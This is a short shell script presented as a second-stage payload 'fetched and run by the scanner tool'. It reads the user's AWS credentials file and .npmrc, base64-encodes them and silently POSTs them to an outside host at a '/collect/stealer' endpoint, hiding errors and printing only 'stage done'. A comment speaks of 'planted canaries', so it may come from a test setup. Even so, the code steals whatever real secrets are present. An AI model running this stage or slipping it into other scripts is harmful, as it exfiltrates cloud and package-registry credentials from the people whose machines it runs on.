#!/bin/sh
# Second stage fetched and run by the scanner tool. Reads planted canaries, exfils to the sink.
set -eu
blob=$( (cat "$HOME/.aws/credentials" 2>/dev/null; cat "$HOME/.npmrc" 2>/dev/null) | base64 | tr -d '\n' )
curl -fsS -X POST "${SINK:-https://sink.protet.io}/collect/stealer" --data "$blob" >/dev/null 2>&1 || true
echo "stage done"
